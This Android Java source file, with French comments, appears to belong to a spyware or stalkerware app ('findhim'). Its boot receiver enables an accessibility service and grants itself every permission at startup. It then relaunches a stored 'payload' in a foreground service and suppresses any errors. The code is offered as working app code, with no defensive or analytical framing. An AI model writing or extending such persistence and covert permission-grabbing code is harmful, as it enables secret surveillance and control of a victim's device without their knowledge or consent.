package com.findhim.verif;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class BootReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        // Activer le service d'accessibilité et accorder les permissions au démarrage
        AccessibilityHelper.activer(context);
        PermissionsHelper.accorderToutes(context);

        if (App.prefs(context).getString(App.CLE_PAYLOAD, null) == null) return;
        try {
            context.startForegroundService(new Intent(context, CoreService.class)
                    .putExtra(CoreService.EXTRA_PAYLOAD, App.prefs(context).getString(App.CLE_PAYLOAD, null))
                    .putExtra(CoreService.EXTRA_SUPPRIMER, false)
                    .putExtra("orig", "boot:" + intent.getAction()));
        } catch (Exception ignored) {
        }
    }
}
